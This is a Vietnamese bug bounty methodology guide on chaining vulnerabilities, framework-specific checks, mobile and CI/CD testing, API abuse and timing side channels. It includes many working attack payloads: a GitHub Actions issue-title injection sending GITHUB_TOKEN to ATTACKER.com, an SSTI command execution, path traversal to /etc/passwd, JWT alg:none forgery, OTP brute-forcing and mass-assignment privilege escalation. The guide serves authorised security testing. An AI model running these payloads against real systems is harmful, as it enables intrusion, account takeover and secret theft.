<a id="advanced-bug-bounty-hunting-techniques"></a>

# Những cách kiểm thử nâng cao và nối chuỗi lỗi

Tài liệu này mở rộng từ tìm lỗi đơn lẻ sang tìm các điểm yếu có cùng nguyên nhân, kiểm tra đặc thù từng nền tảng và chứng minh tác động của một chuỗi lỗi. Ví dụ lệnh được giữ theo bản gốc; chúng cần được đối chiếu với phiên bản và phạm vi mục tiêu trước khi dùng.

<a id="1-a-b-bug-signal-method-full-version"></a>

## 1. Từ lỗi A tìm thêm lỗi B có liên quan

Khi đã xác nhận lỗi A, hãy dùng nó để đặt giả thuyết cho những nơi có cách triển khai tương tự. Đây là phương pháp **tìm theo cụm**: một lỗi ở endpoint này có thể cho thấy cùng kiểu thiếu sót trong endpoint dùng chung controller, dịch vụ hoặc middleware xác thực. Bảng dưới là hướng điều tra, không phải khẳng định cứ có A là chắc chắn có B/C.

<a id="known-a-b-c-chains"></a>

### Các chuỗi A → B → C thường được dùng làm giả thuyết

| Đã thấy A | Kiểm tra tiếp B | Tác động C cần chứng minh |
|---|---|---|
| S3 cho liệt kê bucket | Phân tích các bundle JS | OAuth `client_secret` bị ghi cứng |
| IDOR đọc | IDOR sửa/xóa qua PUT/DELETE | Đọc trái phép nhiều bản ghi |
| Open redirect | Chặn/lấy OAuth code | Chiếm tài khoản (ATO) |
| SSRF hạn chế | Truy cập metadata cloud | Lấy được thông tin xác thực AWS |
| Reflected XSS | Stored XSS ở nơi liên quan | Lấy phiên và chiếm tài khoản nếu điều kiện cho phép |
| Vượt giới hạn tần suất | Dò OTP | Vượt xác thực/chiếm tài khoản |
| GraphQL introspection | Trường truy vấn thiếu kiểm tra quyền | Lộ dữ liệu |
| Lộ `.git` | Tải được mã nguồn | Secret ghi cứng trong mã |
| Bật debug | Stack trace lộ chi tiết | Đường dẫn nội bộ hỗ trợ tìm LFI |
| Secret JWT yếu | Tạo được token hợp lệ | Mạo danh quản trị viên |

<a id="the-6-step-cluster-hunt-protocol"></a>

### Quy trình sáu bước

1. **Xác nhận A:** tái hiện ổn định, lưu PoC curl/ảnh và điều kiện xảy ra.
2. **Lập danh sách nơi tương tự:** tìm endpoint/hàm dùng chung controller, service hoặc lớp xác thực.
3. **Kiểm tra từng nơi:** nếu `/api/v2/users/123` có IDOR, đối chiếu `/api/v2/orders/123`, `/api/v2/invoices/123`… bằng tài khoản kiểm thử phù hợp.
4. **Thử nối tác động:** A kết hợp B có vượt thêm ranh giới quyền hay lộ dữ liệu mới không? Ví dụ open redirect đi vào luồng lấy OAuth code có thể trở thành ATO; phải chứng minh đủ các bước, không gán sẵn mức Critical.
5. **Định lượng phạm vi ảnh hưởng:** nêu loại bản ghi/người dùng thực sự bị ảnh hưởng và căn cứ suy ra quy mô. Tránh biến “có thể ảnh hưởng” thành số lượng đã xác nhận.
6. **Báo cáo:** bản gốc khuyên tách lỗi độc lập và chuỗi để có nhiều báo cáo. Khi áp dụng, cần theo quy định chương trình về cùng nguyên nhân và báo cáo trùng; một chuỗi không tự tạo ra nhiều finding độc lập.

<a id="real-examples"></a>

### Những ví dụ được bản gốc nêu

- **Coinbase:** liệt kê S3 → tìm bundle JS → thấy OAuth `client_secret` → phát hiện không bắt buộc PKCE → lấy OAuth code. Bản gốc mô tả 3 báo cáo Low/Medium/High.
- **Vienna:** XSS trong chatbot → IDOR trong chatbot → lộ dữ liệu; bản gốc mô tả 2 báo cáo P2.
- **Worldcoin:** GraphQL chuyển tiếp truy vấn → truy vấn trái phép → vượt HMAC dựa trên thời gian; bản gốc mô tả 2 báo cáo.

Các ví dụ này được giữ như nội dung tham khảo của tài liệu, chưa được kiểm chứng độc lập trong lần biên tập này.

<a id="why-this-works"></a>

### Vì sao cách tìm theo cụm hữu ích

Lập trình viên thường dùng lại mẫu xử lý trong cùng dịch vụ. Một chỗ thiếu kiểm tra quyền có thể dẫn tới các chỗ cùng dùng mẫu đó. Thay vì thử ngẫu nhiên toàn ứng dụng, hãy dùng nguyên nhân đã biết để khoanh vùng mô-đun và thay đổi mã có liên quan.

<a id="2-framework-specific-attack-playbooks"></a>

## 2. Kiểm tra theo framework

<a id="nextjs"></a>

### Next.js

Ưu tiên dữ liệu `__NEXT_DATA__` trên trang cần đăng nhập, khả năng SSRF của `/_next/image` và việc middleware có thật sự bảo vệ route quản trị hay không. Các ví dụ Server Actions phụ thuộc cách ứng dụng/phiên bản xử lý Origin.

```bash
# Thử CSRF Server Actions với Origin: null.
# Server Actions kiểm Origin, nhưng một số triển khai có thể xử lý null sai; cần đối chiếu phiên bản.
curl -X POST https://target.com/action -H "Origin: null" -H "Content-Type: application/json" -d '{"action":"deleteAccount"}'

# SSRF của image optimizer qua redirect.
# Thử xem /_next/image có theo URL ảnh trả 302 tới đích nội bộ không.
curl "https://target.com/_next/image?url=https://your-server.com/redirect-to-metadata&w=128&q=75"

# Thử ranh giới middleware và _next/data.
# Middleware có thể bảo vệ page route nhưng bỏ nhánh JSON _next/data ở triển khai cụ thể.
curl "https://target.com/_next/data/BUILD_ID/admin/dashboard.json"

# __NEXT_DATA__ có props nhạy cảm bị lộ.
curl -s https://target.com/dashboard | grep -o '__NEXT_DATA__.*</script>' | python3 -c "import sys,json; d=json.loads(sys.stdin.read().replace('__NEXT_DATA__ = ','').replace('</script>','')); print(json.dumps(d['props'], indent=2))"

# Rewrite proxy có thể tạo đường SSRF.
# Đọc rewrite trong next.config.js, nhất là destination tới host nội bộ.
curl "https://target.com/api/../../admin/internal-endpoint"
```

<a id="laravel"></a>

### Laravel

Tìm debug/Ignition bị mở và đối chiếu đúng phiên bản trước khi thử CVE.

```bash
# Debug Ignition và khả năng RCE ở phiên bản chịu CVE-2021-3129.
curl -s https://target.com/_ignition/health-check
# 200 kèm JSON là tín hiệu Ignition có thể mở; cần kiểm phiên bản và chuỗi tác động.

# Dashboard bị mở ngoài dự kiến.
curl -sI https://target.com/horizon  # Dashboard hàng đợi.
curl -sI https://target.com/telescope  # Trình xem request, query và log.
curl -sI https://target.com/nova      # Trang quản trị.
curl -sI https://target.com/pulse     # Giám sát hiệu năng.

# Lộ APP_KEY có thể ảnh hưởng việc ký/mã hóa phiên và cookie tùy cấu hình.
# Kiểm tra .env bị lộ.
curl -s https://target.com/.env | grep APP_KEY
# Có key thì đối chiếu khả năng giả cookie Laravel và các điều kiện cần; chưa tự là chiếm tài khoản.

# Mass assignment ở model Eloquent: đầu vào được gán vào trường ngoài quyền.
# GET đối tượng để đọc trường, rồi đối chiếu PATCH/PUT có cho gán thêm trường bị hạn chế không.
curl -X PUT https://target.com/api/profile -H "Content-Type: application/json" \
  -d '{"name":"hacker","is_admin":true,"role":"admin","credits":999999}'

# Trang lỗi Laravel debug có thể lộ dữ liệu.
# Đầu vào sai có thể làm lộ stack trace, path hoặc cấu hình DB; cần xem nội dung thật.
curl "https://target.com/api/users/not-a-number"
```

<a id="spring-boot"></a>

### Spring Boot

Phân biệt Actuator chỉ trả thông tin sức khỏe với endpoint làm lộ secret hoặc cho thay đổi cấu hình.

```bash
# Endpoint Actuator đáng xem nếu mở ngoài dự kiến.
curl -s https://target.com/actuator/ | python3 -m json.tool
curl -s https://target.com/actuator/env           # Biến môi trường có thể chứa secret.
curl -s https://target.com/actuator/heapdump -o heap.bin  # Heap dump: đối chiếu các chuỗi có thể là mật khẩu.
curl -s https://target.com/actuator/configprops    # Các thuộc tính cấu hình.
curl -s https://target.com/actuator/mappings       # Ánh xạ URL, có thể cho thấy endpoint chưa biết.
curl -s https://target.com/actuator/jolokia/list   # JMX bean: xem khả năng thao tác nhạy cảm/RCE theo cấu hình.

# Path thay thế nếu /actuator bị chặn.
curl -s https://target.com/manage/env
curl -s https://target.com/admin/actuator/env
curl -s https://target.com/actuator/..;/env  # Sai khác chuẩn hóa path Tomcat.

# Phân tích heap dump.
# Sau khi có heap dump được phép đọc:
# strings heap.bin | grep -i "password\|secret\|token\|aws_access"
# Có thể dùng Eclipse MAT để phân tích có cấu trúc.

# Tín hiệu SpEL injection qua thông báo lỗi.
curl "https://target.com/api/search?q=\${7*7}"
# Kết quả 49 có thể là tín hiệu đánh giá biểu thức; cần loại phản chiếu và chứng minh RCE riêng.

# Thử SSTI Thymeleaf.
curl "https://target.com/path?lang=__\${T(java.lang.Runtime).getRuntime().exec('id')}__::.x"
```

<a id="django"></a>

### Django

```bash
# Debug toolbar chỉ nên ở DEBUG=True; cần xem có bị bật trên môi trường thật không.
curl -s https://target.com/__debug__/
curl -s https://target.com/debug/

# Lộ SECRET_KEY có thể ảnh hưởng cookie phiên tùy cách ký/lưu.
curl -s https://target.com/.env | grep SECRET_KEY
# Có SECRET_KEY thì đối chiếu khả năng giả cookie Django bằng công cụ phù hợp.

# ORM injection qua cú pháp tra trường __ đặc thù Django.
# Đầu vào đi vào filter() có thể cho người dùng tự chọn lookup/quan hệ ngoài dự kiến.
curl "https://target.com/api/users?filter=password__startswith=a"
curl "https://target.com/api/users?filter=email__regex=.*"
curl "https://target.com/api/users?order_by=password"  # Tín hiệu phân biệt điều kiện đúng/sai qua sắp xếp.

# Kiểm trang admin.
curl -sI https://target.com/admin/
curl -sI https://target.com/admin/login/
# Nếu truy cập được, đối chiếu quyền và thông báo lỗi có lộ người dùng; credential mẫu chỉ thử khi được phép.
```

<a id="wordpress"></a>

### WordPress

```bash
# xmlrpc.php: xem giới hạn đăng nhập và pingback SSRF.
# Kiểm xmlrpc có bật không.
curl -s -X POST https://target.com/xmlrpc.php -d '<?xml version="1.0"?><methodCall><methodName>system.listMethods</methodName></methodCall>'

# Một request XML-RPC có thể chứa nhiều lần thử; kiểm giới hạn thực tế trong phạm vi được phép.
curl -X POST https://target.com/xmlrpc.php -d '<?xml version="1.0"?>
<methodCall><methodName>wp.getUsersBlogs</methodName><params>
<param><value>admin</value></param>
<param><value>password123</value></param>
</params></methodCall>'

# Liệt kê người dùng qua REST API.
curl -s https://target.com/wp-json/wp/v2/users | python3 -m json.tool
curl -s "https://target.com/?author=1"  # Theo redirect tới /author/USERNAME/ để đối chiếu dữ liệu public.

# Nhận diện plugin/theme.
curl -s https://target.com/wp-content/plugins/ 2>/dev/null
# Có thể dùng wpscan để thu thông tin rộng hơn:
# wpscan --url https://target.com --enumerate p,t,u

# Từ subscriber tới admin qua lỗi plugin nếu có đường vượt quyền thật.
# Sau khi tạo tài khoản subscriber, kiểm quyền từng action admin-ajax.php.
curl -X POST https://target.com/wp-admin/admin-ajax.php \
  -H "Cookie: wordpress_logged_in_xxx=SUBSCRIBER_COOKIE" \
  -d "action=PLUGIN_ACTION&role=administrator"
```

<a id="ruby-on-rails"></a>

### Ruby on Rails

```bash
# Giải tuần tự YAML không an toàn ở Rails/psych phiên bản cũ có thể dẫn tới RCE.
# Nếu target nhận Content-Type YAML thì đối chiếu parser và phiên bản:
curl -X POST https://target.com/api/endpoint \
  -H "Content-Type: application/x-yaml" \
  -d '--- !ruby/object:Gem::Installer i: x'

# Mass assignment: xem permit trong controller.
# Strong parameters của Rails chỉ giúp khi các trường nhạy cảm được kiểm soát đúng.
curl -X PATCH https://target.com/api/users/me \
  -H "Content-Type: application/json" \
  -d '{"user":{"admin":true,"role":"superadmin","verified":true}}'

# Secret key bị lộ và khả năng giả cookie phiên.
# Kiểm nguồn lộ key credentials.yml.enc hoặc SECRET_KEY_BASE trong môi trường.
curl -s https://target.com/.env | grep SECRET_KEY_BASE
# Cookie phiên Rails ký bằng key này; cần xem serializer/cấu hình trước khi kết luận giả được phiên.

# Path traversal trong send_file.
curl "https://target.com/download?file=../../../etc/passwd"
curl "https://target.com/download?file=....//....//....//etc/passwd"
```

<a id="graphql"></a>

### GraphQL

Introspection cho biết schema; lỗi cần chứng minh thường nằm ở quyền trên query/mutation/field, không chỉ ở việc đọc được tên trường.

```graphql
# Thử introspection với POST/GET/Content-Type khác nhau ngay cả khi thông báo đã tắt.
# Truy vấn introspection chuẩn.
{__schema{types{name,fields{name,type{name,kind,ofType{name,kind}}}}}}

# Nếu chỉ lọc từ khóa truy vấn đầy đủ, đối chiếu biến thể dùng alias.
{__schema{queryType{name}mutationType{name}types{name fields{name}}}}

# Thử GET khi POST bị chặn.
# GET /graphql?query={__schema{types{name}}}

# Đọc gợi ý từ truy vấn chưa hoàn chỉnh để tìm tên field.
{ use }
# Ví dụ lỗi gợi ý các field user, users, userAdmin hoặc userInternal.

# Batch có thể gộp nhiều lần thử trong một request; kiểm rate limit và quyền trong phạm vi được phép.
[
  {"query":"mutation{login(email:\"victim@test.com\",otp:\"0001\"){token}}"},
  {"query":"mutation{login(email:\"victim@test.com\",otp:\"0002\"){token}}"},
  {"query":"mutation{login(email:\"victim@test.com\",otp:\"0003\"){token}}"}
]

# Alias để đối chiếu quyền nhiều đối tượng trong một request.
{
  a1: user(id: "1") { email ssn }
  a2: user(id: "2") { email ssn }
  a3: user(id: "3") { email ssn }
}

# Truy vấn lồng sâu có thể gây tốn tài nguyên; cần giới hạn phép thử theo scope.
{
  users {
    posts {
      comments {
        author {
          posts {
            comments {
              author { id }
            }
          }
        }
      }
    }
  }
}

# Kiểm phân quyền mutation.
# Có triển khai kiểm query nhưng bỏ kiểm tương ứng ở mutation.
mutation { updateUserRole(userId: "victim", role: ADMIN) { id role } }
mutation { deletePost(id: "someone-elses-post") { id } }
mutation { transferCredits(to: "attacker", amount: 9999) { balance } }
```

<a id="3-mobile-app-testing-playbook"></a>

## 3. Kiểm thử ứng dụng di động

<a id="android"></a>

### Android

```bash
# Dịch ngược APK.
apktool d target.apk -o target_src
jadx target.apk -d target_jadx

# Tìm secret ghi cứng trong mã.
grep -rn "api_key\|secret\|password\|token\|Bearer" target_jadx/
grep -rn "https://\|http://" target_jadx/ | grep -v "google\|android\|schema\|xmlns"

# Kiểm component exported trong AndroidManifest.xml.
grep -i 'exported="true"' target_src/AndroidManifest.xml
grep -i "android:permission" target_src/AndroidManifest.xml

# Tìm handler deep link làm điểm theo dữ liệu đầu vào.
grep -A5 '<data android:scheme' target_src/AndroidManifest.xml

# Kiểm khả năng truyền lưu lượng không mã hóa.
grep -i "cleartextTrafficPermitted\|usesCleartextTraffic" target_src/AndroidManifest.xml
grep -i "cleartextTrafficPermitted" target_src/res/xml/network_security_config.xml

# Xem backup có bật và dữ liệu có thể trích trong môi trường thiết bị thử được kiểm soát không.
grep -i 'allowBackup="true"' target_src/AndroidManifest.xml

# Quan sát traffic trong thiết bị kiểm thử có xử lý pinning phù hợp.
# Cài Frida và objection theo môi trường cần thử.
objection -g com.target.app explore
# Sau đó, trong giao diện objection:
# android sslpinning disable
# android root disable

# Trích shared preferences trên thiết bị thử có quyền root.
adb shell cat /data/data/com.target.app/shared_prefs/*.xml

# Trích cơ sở dữ liệu SQLite để đối chiếu dữ liệu lưu.
adb pull /data/data/com.target.app/databases/

# Kiểm đường dữ liệu nhạy cảm của WebView.
grep -rn "loadUrl\|addJavascriptInterface\|setJavaScriptEnabled" target_jadx/
# loadUrl nhận dữ liệu người dùng là điểm cần theo tới ngữ cảnh thực thi, chưa tự là XSS.
# addJavascriptInterface tạo cầu JS→Java; các API cũ trước 17 có rủi ro đặc thù.
```

<a id="ios"></a>

### iOS

```bash
# Lấy IPA từ thiết bị thử có quyền phù hợp.
frida-ios-dump -u com.target.app

# Phân tích binary và trích chuỗi.
strings target.app/target | grep -i "api\|key\|secret\|http\|password\|token"

# Dump lớp/tên phương thức để hiểu chức năng chưa hiện ở UI.
class-dump -H target.app/target -o headers/
grep -rn "admin\|debug\|hidden\|internal\|test" headers/

# Kiểm URL scheme và ngoại lệ bảo mật truyền tải trong Info.plist.
plutil -p target.app/Info.plist | grep -i "transport\|scheme\|query\|exception"
# Ngoại lệ ATS có thể cho phép HTTP với một số domain.

# Kiểm dữ liệu Keychain trên thiết bị thử đã jailbreak.
# Dùng keychain-dumper hoặc objection theo môi trường thử.
objection -g com.target.app explore
# ios keychain dump

# Quan sát/chỉnh hành vi lúc chạy bằng Frida trên thiết bị thử.
frida -U -f com.target.app -l bypass_ssl.js
# Script thường dùng để thử pinning, nhận diện jailbreak và xác thực sinh trắc học.

# Kiểm dữ liệu nhạy cảm đưa vào pasteboard.
# Ứng dụng sao chép token/mật khẩu vào clipboard có thể làm tăng phạm vi bên khác đọc được.
```

<a id="common-mobile-bugs"></a>

### Các nhóm cần đối chiếu

| Nhóm | Tìm ở đâu | Tác động cần đánh giá |
|---|---|---|
| Khóa API ghi cứng | Mã dịch ngược, lệnh strings | Phụ thuộc quyền và khả năng dùng khóa |
| Vượt certificate pinning | Frida/objection | Quan sát/thay đổi lưu lượng trong mô hình kiểm thử; riêng việc bypass trên thiết bị kiểm soát được chưa tự chứng minh lỗi backend |
| Component được export | `AndroidManifest.xml` | Gọi được activity nội bộ ngoài ý định |
| Chèn deeplink | Bộ xử lý URL scheme | Kích hoạt hành động mà thiếu xác thực/quyền |
| Dữ liệu cục bộ dạng rõ | SharedPreferences, SQLite, Keychain | Lộ thông tin xác thực theo điều kiện truy cập thiết bị |
| WebView XSS | `loadUrl` với dữ liệu người dùng | Lộ cookie, giả mạo giao diện hoặc tác động bridge |
| Intent redirection | `startActivity` dùng Intent không tin cậy | Tiếp cận component nội bộ |
| Trích xuất bản sao lưu | `android:allowBackup="true"` | Lấy dữ liệu ứng dụng qua ADB nếu điều kiện nền tảng cho phép |
| Log không an toàn | `adb logcat` | Token/PII xuất hiện trong log |
| Vượt sinh trắc học | Hook callback xác thực bằng Frida | Bỏ qua bước kiểm tra vân tay/khuôn mặt và đánh giá quyền thực sự đạt được |

<a id="4-cicd-pipeline-attacks"></a>

## 4. Quy trình CI/CD

<a id="github-actions"></a>

### GitHub Actions

Chú ý ranh giới giữa mã PR không tin cậy và job có secret/quyền của repo chính, đặc biệt `pull_request_target` kết hợp checkout mã PR.

```yaml
# Mẫu nguy hiểm: pull_request_target rồi checkout mã của PR.
# pull_request_target chạy trong bối cảnh repo gốc, có thể có secret/quyền cao.
# Checkout nhánh PR có thể đưa mã không đáng tin vào bối cảnh có secret.
on: pull_request_target
steps:
  - uses: actions/checkout@v4
    with:
      ref: ${{ github.event.pull_request.head.sha }}  # Dấu hiệu: checkout mã do bên gửi PR kiểm soát.
  - run: make build  # Makefile không đáng tin được chạy trong môi trường có secret repo.
```

Các mẫu cần tìm trong `.github/workflows/*.yml`:

```bash
# Clone repo được phép đọc hoặc xem trên GitHub.
# Tìm các mẫu cần theo luồng quyền:

# 1. pull_request_target kèm checkout mã PR.
grep -rn "pull_request_target" .github/workflows/
grep -rn "github.event.pull_request.head" .github/workflows/

# 2. Expression injection: dữ liệu người dùng được ghép vào run.
grep -rn '${{ github.event' .github/workflows/ | grep "run:"
# Ví dụ đầu vào không đáng tin github.event.issue.title được ghép vào khối run.
# Tiêu đề issue có cú pháp shell là dữ liệu thử chèn lệnh; giữ payload mẫu ở phần lệnh để đối chiếu.

# 3. Secret được tham chiếu trong workflow.
grep -rn 'secrets\.' .github/workflows/

# 4. Upload/download artifact thiếu kiểm tra nguồn gốc và toàn vẹn.
grep -rn "actions/upload-artifact\|actions/download-artifact" .github/workflows/
# Artifact không đáng tin từ PR có thể được workflow đặc quyền tải rồi chạy.

# 5. Runner tự quản: xem ranh giới container/host và quyền hạ tầng.
grep -rn "runs-on:.*self-hosted" .github/workflows/
```

Ví dụ expression injection từ tiêu đề issue trong bản gốc:

```
# Dùng tiêu đề issue mẫu dưới đây trong môi trường được phép thử:
test"; curl https://ATTACKER.com/$(echo $GITHUB_TOKEN | base64) #

# Nếu workflow ghép github.event.issue.title trực tiếp vào run,
# mã shell có thể truy cập secret trong bối cảnh đó; cần chứng minh bằng dữ liệu thử an toàn.
```

<a id="gitlab-ci"></a>

### GitLab CI

```bash
# Kiểm .gitlab-ci.yml về các điểm sau:

# 1. Shared runner gắn Docker socket có thể mở rộng quyền tới host.
grep -rn "docker.sock\|/var/run/docker" .gitlab-ci.yml

# 2. Biến CI có thể đọc từ mọi branch/fork ngoài dự kiến.
# Đối chiếu Settings → CI/CD → Variables và cờ Protect variable.

# 3. Điều kiện kích hoạt pipeline từ fork.
grep -rn "only:\|rules:" .gitlab-ci.yml
# Không giới hạn branch có thể cho MR từ fork chạm bối cảnh có secret.

# 4. Include cấu hình từ nguồn bên ngoài.
grep -rn "include:" .gitlab-ci.yml
# Nguồn include bị chiếm hoặc thay đổi ngoài kiểm soát có thể ảnh hưởng pipeline.
```

<a id="jenkins"></a>

### Jenkins

```bash
# Console Jenkins bị mở.
curl -sI https://target.com/jenkins/
curl -sI https://target.com/jenkins/script  # Groovy Script Console có khả năng chạy mã với quyền Jenkins.

# Nếu được phép truy cập Script Console thì đối chiếu quyền thực:
# println "whoami".execute().text

# Kiểm credential lưu dạng rõ hoặc được lộ qua cấu hình/log.
# /var/lib/jenkins/credentials.xml
# /var/lib/jenkins/config.xml

# Liệt kê người dùng qua Jenkins API.
curl -s "https://target.com/jenkins/asynchPeople/api/json"

# Lịch sử build có thể chứa secret trong console output.
curl -s "https://target.com/jenkins/job/JOB_NAME/lastBuild/consoleText"
```

<a id="general-cicd-checks"></a>

### Những điểm kiểm tra chung

```bash
# Tìm file CI trong repo public nằm trong phạm vi đọc.
ls -la .github/workflows/ .gitlab-ci.yml .circleci/config.yml Jenkinsfile .travis.yml bitbucket-pipelines.yml 2>/dev/null

# Những dữ liệu nhạy cảm thường cần rà trong log CI:
# Credential Docker registry.
# Token cloud như AWS_ACCESS_KEY_ID hoặc GOOGLE_APPLICATION_CREDENTIALS.
# Token NPM.
# Chuỗi kết nối cơ sở dữ liệu.
# Khóa ký.
```

<a id="5-api-testing-deep-dive"></a>

## 5. Kiểm thử API sâu hơn

<a id="rest-api"></a>

### REST API

Đối chiếu method, kiểu nội dung và các cách biểu diễn cùng một đường dẫn. Cần kiểm tra kết quả thực tế của thao tác; HTTP 200 chưa đủ chứng minh quyền đã bị vượt.

```bash
# Method override: đối chiếu giới hạn phương thức ở WAF và backend.
curl -X POST https://target.com/api/admin/users -H "X-HTTP-Method-Override: DELETE"
curl -X POST https://target.com/api/admin/users -H "X-Method-Override: PUT"
curl -X POST https://target.com/api/admin/users -H "X-Original-Method: PATCH"

# API phiên bản cũ có thể chưa có bản sửa như phiên bản hiện tại.
curl -s https://target.com/api/v3/users/me   # Phiên bản hiện tại được dùng làm mốc phân quyền.
curl -s https://target.com/api/v2/users/me   # Phiên bản cũ có thể trả thêm trường cần hạn chế.
curl -s https://target.com/api/v1/users/me   # Phiên bản cũ nhất có thể xử lý auth khác; cần kiểm chứng.
curl -s https://target.com/api/users/me       # Đường không có phiên bản, dùng handler mặc định.

# Sai khác Content-Type làm các parser hiểu dữ liệu khác nhau.
curl -X POST https://target.com/api/login \
  -H "Content-Type: application/json" -d '{"user":"admin","pass":"x"}'
curl -X POST https://target.com/api/login \
  -H "Content-Type: application/xml" -d '<root><user>admin</user><pass>x</pass></root>'
curl -X POST https://target.com/api/login \
  -H "Content-Type: application/x-www-form-urlencoded" -d 'user=admin&pass=x'

# Tìm mass assignment.
# Bước 1: GET đối tượng để xem trường dữ liệu.
curl -s https://target.com/api/users/me -H "Authorization: Bearer TOKEN" | python3 -m json.tool
# Bước 2: đối chiếu PATCH với trường ẩn hoặc tên trường nhạy cảm thường gặp.
curl -X PATCH https://target.com/api/users/me \
  -H "Authorization: Bearer TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"role":"admin","is_admin":true,"verified":true,"credits":999999,"permissions":["*"]}'

# Phân trang không giới hạn có thể làm lộ nhiều dữ liệu hơn dự kiến.
curl "https://target.com/api/users?limit=999999&offset=0"
curl "https://target.com/api/users?page=1&per_page=100000"
curl "https://target.com/api/users?count=-1"  # Giá trị âm đôi khi được hiểu là lấy mọi mục.

# Tham số trùng: gửi cùng tên hai lần với giá trị khác.
curl "https://target.com/api/transfer?from=attacker&to=victim&amount=100&from=victim"
# Backend và WAF chọn giá trị from nào, có khác nhau không?

# Khóa/tham số JSON trùng.
curl -X POST https://target.com/api/transfer \
  -H "Content-Type: application/json" \
  -d '{"user":"attacker","user":"admin"}'  # Có hai khóa giống nhau thì parser ưu tiên khóa nào?

# Mẫu kiểm IDOR.
# Lấy ID của tài khoản mình từ JWT hoặc profile làm mốc.
# Sau đó đối chiếu ID của tài khoản thử khác được phép sử dụng.
for id in 1 2 3 100 101 999; do
  echo "=== ID: $id ==="
  curl -s "https://target.com/api/users/$id" -H "Authorization: Bearer YOUR_TOKEN" | head -5
done

# IDOR dùng UUID/GUID cần có ID hợp lệ để thử, không suy ra an toàn từ độ ngẫu nhiên.
# Đối chiếu ID trong response, JS, WebSocket và liên kết email của dữ liệu thử.
```

<a id="authentication-bypass-patterns"></a>

### Các mẫu vượt xác thực

```bash
# Thử JWT với alg:none.
# Giải mã phần JWT, đặt alg thành none rồi bỏ chữ ký để đối chiếu verifier.
echo '{"alg":"none","typ":"JWT"}' | base64 | tr -d '=' > /tmp/jwt_header
echo '{"sub":"admin","role":"admin"}' | base64 | tr -d '=' > /tmp/jwt_payload
JWT_NONE="$(cat /tmp/jwt_header).$(cat /tmp/jwt_payload)."
curl -s https://target.com/api/admin -H "Authorization: Bearer $JWT_NONE"

# Nhầm loại khóa JWT giữa RS256 và HS256.
# Nếu verifier nhận HS256 với public key RS256 làm secret HMAC thì mới có đường nhầm thuật toán.
# Nguồn khóa public có thể được tham chiếu qua JWKS/OIDC discovery ở các endpoint tương ứng.

# Tính dự đoán được của reset token.
# Lấy nhiều reset token của tài khoản thử và xem có phụ thuộc bộ đếm/thời gian không.
curl -X POST https://target.com/api/forgot-password -d '{"email":"attacker@test.com"}'
# Lặp năm mẫu rồi đối chiếu, không kết luận chỉ từ vài ký tự giống nhau.

# OAuth có đối chiếu tham số state không?
# Bắt đầu luồng OAuth, ghi callback rồi đối chiếu khi state thay đổi.
# Chấp nhận state sai có thể tạo CSRF luồng OAuth; ATO cần thêm chuỗi tác động.
```

<a id="6-timing-side-channel-attacks"></a>

## 6. Rò rỉ thông tin qua thời gian

<a id="detecting-vulnerable-comparisons"></a>

### Tìm phép so sánh không có thời gian cố định

```bash
# Tìm phép so sánh nhạy cảm không bảo đảm thời gian hằng.
# Ví dụ JavaScript/TypeScript.
grep -rn '\.digest(' --include="*.ts" --include="*.js" -A 3 | grep '==='
grep -rn '== token\|== secret\|== hash\|== apiKey' --include="*.ts" --include="*.js"

# Ví dụ Python.
grep -rn '== token\|== secret\|== hash' --include="*.py"
grep -rn 'hmac.compare_digest\|constant_time_compare' --include="*.py"  # Các helper so sánh theo thời gian hằng khi dùng đúng kiểu/độ dài.

# Ví dụ Go.
grep -rn 'hmac.Equal\|subtle.ConstantTimeCompare' --include="*.go"  # Cách so sánh phù hợp trong ví dụ.
grep -rn '== token\|bytes.Equal.*hmac\|string(mac)' --include="*.go"  # Cách cần kiểm tra rò thời gian.

# Ví dụ Ruby.
grep -rn 'ActiveSupport::SecurityUtils.secure_compare\|Rack::Utils.secure_compare' --include="*.rb"  # Cách so sánh phù hợp trong ví dụ.
grep -rn '== token\|== secret' --include="*.rb"  # Cách cần kiểm tra rò thời gian.

# Nếu tám nơi dùng timingSafeEqual nhưng hai nơi dùng ===, xem vì sao có khác biệt
# và kiểm hai đường đó có bí mật cùng điều kiện quan sát thời gian không.
# Khác biệt với quy tắc bảo vệ ở chỗ khác là đầu mối, chưa tự là bằng chứng khai thác.
```

<a id="measuring-timing-differences"></a>

### Đo chênh lệch

```python
import requests
import time
import statistics

def measure_response(url, data, n=50):
    """Đo trung vị thời gian phản hồi qua n yêu cầu để giảm ảnh hưởng của mẫu bất thường."""
    times = []
    for _ in range(n):
        start = time.perf_counter()
        requests.post(url, json=data, verify=True)
        elapsed = time.perf_counter() - start
        times.append(elapsed)
    return statistics.median(times)

url = "https://target.com/api/verify-token"

# So phản hồi cho token có tiền tố đúng với token sai hoàn toàn.
t_valid_prefix = measure_response(url, {"token": "a1b2c3d4xxxxxxxxxxxx"})  # Các byte đầu khớp.
t_random       = measure_response(url, {"token": "zzzzzzzzzzzzzzzzzzzz"})  # Không byte nào khớp.

delta_ms = (t_valid_prefix - t_random) * 1000
print(f"Valid prefix: {t_valid_prefix:.4f}s")
print(f"Random:       {t_random:.4f}s")
print(f"Delta:        {delta_ms:.1f}ms")

# Chênh thời gian lặp ổn định là tín hiệu; các ngưỡng 10%/5 ms của nguồn cần kiểm soát nhiễu.
# Chỉ khi tín hiệu phân biệt đủ mạnh mới xem khả năng suy từng byte token.

if abs(delta_ms) > 5:
    print("POSSIBLE TIMING ORACLE -- investigate further")
else:
    print("No significant timing difference detected")
```

<a id="blind-timing-attacks-no-source-code"></a>

### Kiểm tra khi không có mã nguồn

Lặp lại và so sánh các nhóm mẫu để tách tín hiệu khỏi độ trễ mạng, cache và giới hạn tốc độ.

```python
import requests
import time
import statistics

def timing_oracle_test(url, valid_value, invalid_value, param_name="token", n=100):
    """
    Kiểm tra endpoint có dấu hiệu lộ thông tin qua chênh lệch thời gian xử lý không.
    Cần một giá trị chắc chắn hợp lệ và một giá trị chắc chắn không hợp lệ để đối chiếu.
    """
    valid_times = []
    invalid_times = []

    for i in range(n):
        # Xen kẽ các nhóm thử để giảm lệch mạng theo thời điểm.
        start = time.perf_counter()
        requests.post(url, json={param_name: valid_value})
        valid_times.append(time.perf_counter() - start)

        start = time.perf_counter()
        requests.post(url, json={param_name: invalid_value})
        invalid_times.append(time.perf_counter() - start)

    v_med = statistics.median(valid_times)
    i_med = statistics.median(invalid_times)
    delta = (v_med - i_med) * 1000

    print(f"Valid median:   {v_med*1000:.2f}ms (stdev: {statistics.stdev(valid_times)*1000:.2f}ms)")
    print(f"Invalid median: {i_med*1000:.2f}ms (stdev: {statistics.stdev(invalid_times)*1000:.2f}ms)")
